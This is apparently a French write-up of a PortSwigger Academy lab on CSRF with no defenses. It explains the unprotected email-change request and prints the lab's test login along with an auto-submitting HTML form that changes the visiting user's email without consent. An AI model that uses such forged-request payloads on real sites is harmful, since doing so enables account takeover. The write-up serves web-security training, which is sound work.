---
icon: repeat
---

# CSRF — Vulnérabilité sans protection

### CSRF vulnerability with no defenses

{% embed url="https://portswigger.net/web-security/csrf/lab-no-defenses" %}

#### Description

La fonctionnalité de changement d’email de ce laboratoire est vulnérable à une attaque CSRF. L’objectif est de forger une requête côté client qui modifie l’adresse e-mail de l’utilisateur visiteur sans son consentement.

#### Objectif

Créer un contenu HTML qui réalise l’attaque CSRF pour changer l’adresse e-mail du visiteur, puis téléverser ce contenu sur votre _exploit server_.

#### Identifiants

Vous pouvez vous connecter avec le compte suivant :\
**wiener : peter**

<figure><img src="../../.gitbook/assets/{1AC2D6A3-0A85-4891-BABB-8E732898CB4D}.png" alt=""><figcaption></figcaption></figure>

Lors de l’interception, on observe que la requête de changement d’email est une simple requête POST acceptant le paramètre `email`. Il n’y a aucune protection anti-CSRF (pas de token, pas de même origine, etc.), ce qui permet d’automatiser l’envoi du formulaire depuis une page hébergée sur l’exploit server.

#### Payload HTML à déposer sur l’exploit server

Le HTML suivant crée un formulaire ciblant l’URL de changement d’e-mail et le soumet automatiquement lorsque la page est chargée :

```html
<form class="login-form" name="change-email-form" action="https://0a8500d803454f6280a003f700b700a3.web-security-academy.net/my-account/change-email" method="POST">
    <input required="" type="email" name="email" value="admin@hacked.com">
</form>

<script>
   document.forms[0].submit();
</script>
```
